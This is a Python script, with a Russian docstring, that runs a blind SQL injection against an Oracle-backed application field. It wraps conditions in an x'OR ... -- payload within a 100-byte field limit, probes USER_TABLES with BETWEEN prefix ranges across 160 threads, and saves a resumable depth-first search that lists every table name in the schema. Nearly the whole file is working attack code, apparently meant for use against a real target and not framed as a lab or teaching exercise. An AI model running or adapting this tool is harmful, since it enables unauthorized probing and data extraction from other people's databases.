"""Перечисление таблиц схемы приложения через слепой канал.

Имя таблицы не читается напрямую: адрес для посимвольного извлечения не
помещается в лимит поля вместе с проверкой знака. Вместо этого проверяется
существование префикса — имена, попадающие в диапазон [P+c, P+c+1), где c —
очередной символ, и есть все имена, начинающиеся с P+c:

    EXISTS(SELECT 1 FROM USER_TABLES WHERE TABLE_NAME BETWEEN 'ABC' AND 'ABD')

Диапазон упорядочен, поэтому символ ищется перебором алфавита: все
кандидаты проверяются одной волной, берутся все попавшие. Обход в глубину
посещает каждый префикс, а имя таблицы отмечается, когда префикс совпадает
с таблицей целиком.

Обход возобновляемый: позиция в дереве префиксов сохраняется после каждого
узла, поэтому длинный перебор можно продолжить с места обрыва.

    python3 meta_tables.py
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from fast import truth  # noqa: E402

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100
ALPHABET = list('0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_')
DATA = '/vercel/share/v0-project/data/grp'
WORKERS = 160


def check(cond):
    if len(PREFIX + cond + SUFFIX) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B)' % len(PREFIX + cond + SUFFIX))
    return truth(cond, anchored=False)


def next_char(ch):
    return chr(ord(ch) + 1)


def prefix_cond(prefix, ch):
    return ("EXISTS(SELECT 1 FROM USER_TABLES WHERE TABLE_NAME BETWEEN '%s' AND '%s')"
            % (prefix + ch, prefix + next_char(ch)))


def name_cond(name):
    return "EXISTS(SELECT 1 FROM USER_TABLES WHERE TABLE_NAME='%s')" % name


def children(prefix):
    """Символы, продолжающие префикс: одна волна проб по всему алфавиту."""
    def one(ch):
        try:
            return ch, bool(check(prefix_cond(prefix, ch)))
        except ValueError:
            return ch, False

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        results = list(pool.map(one, ALPHABET))
    return [ch for ch, hit in results if hit]


def is_name(name):
    try:
        return bool(check(name_cond(name)))
    except ValueError:
        return False


def path():
    return os.path.join(DATA, 'schema_tables.json')


def load_state():
    if not os.path.exists(path()):
        return {'names': [], 'stack': [['', 0]]}
    try:
        saved = json.load(open(path(), encoding='utf-8'))
    except ValueError:
        saved = {}
    names = saved.get('tables', [])
    stack = saved.get('stack') or [['', 0]]
    return {'names': names, 'stack': stack}


def save_state(state):
    with open(path(), 'w', encoding='utf-8') as fh:
        json.dump({'generatedAt': '2026-12-21',
                   'count': len(state['names']),
                   'tables': state['names'],
                   'stack': state['stack']},
                  fh, ensure_ascii=False, indent=1)


def main():
    state = load_state()
    print('найдено ранее: %d, глубина обхода: %d'
          % (len(state['names']), len(state['stack'])), flush=True)

    while state['stack']:
        frame = state['stack'][-1]
        prefix, idx = frame[0], frame[1]
        if len(frame) < 3:
            kids = children(prefix)
            frame.append(kids)
        kids = frame[2]
        if idx >= len(kids):
            state['stack'].pop()
            save_state(state)
            continue
        frame[1] = idx + 1
        child = prefix + kids[idx]
        if is_name(child) and child not in state['names']:
            state['names'].append(child)
            print('  %s (%d)' % (child, len(state['names'])), flush=True)
        state['stack'].append([child, 0])
        save_state(state)
        print('  узел %s (%d листьев)' % (child, len(state['names'])), flush=True)

    print('таблиц: %d' % len(state['names']), flush=True)
    save_state(state)


if __name__ == '__main__':
    main()
